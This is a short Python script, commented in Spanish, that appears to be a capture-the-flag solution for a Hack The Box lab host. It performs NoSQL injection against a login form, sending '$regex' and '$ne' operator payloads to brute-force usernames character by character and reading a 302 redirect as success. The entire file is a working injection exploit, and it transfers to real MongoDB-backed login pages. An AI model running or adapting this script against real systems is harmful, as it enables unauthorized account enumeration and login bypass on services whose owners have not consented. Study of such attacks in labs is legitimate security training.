#!/usr/bin/python3

from pwn import *
import requests, re, string, signal, pdb, sys, time 

def def_handler(sif, frame):
    print("\n\n[^^] Saliendo...\n")
    sys.exit(1)

# CTRL C
signal.signal(signal.SIGINT, def_handler)

# GLOBAL
login_url = "http://staging-order.mango.htb/"
# Revisamos para otros usuarios
# characters = "bcdefghijklmnopqrstuvwxyz"
characters = string.ascii_lowercase

# Principal Function
def makeNosqlI():
    # Definir el usuario
    username = ""

    # Definimos una barra de progreso
    p1 = log.progress("Fuerza bruta")
    p1.status("[-w-] Iniciando ataque de fuerza bruta")
    time.sleep(2)

    # Definimos el resultado del usuario
    p2 = log.progress("Usuario")

    # Recorrer por cada caracter
    while True:
        for character in characters:

            #DATA
            post_data = {
                'username[$regex]':'^m%s%s.*' % (username, character), 
                'password[$ne]':'admin',
                'login':'login'
            }
            
            p1.status("%s" % post_data)

            # Enviar la peticion
            r = requests.post(login_url, data=post_data, allow_redirects=False)
            
            # Descubrir los caracteres para el usuario
            if r.status_code == 302:
                username += character
                p2.status(username)
                break
        
# MAIN
if __name__ == '__main__':
    makeNosqlI()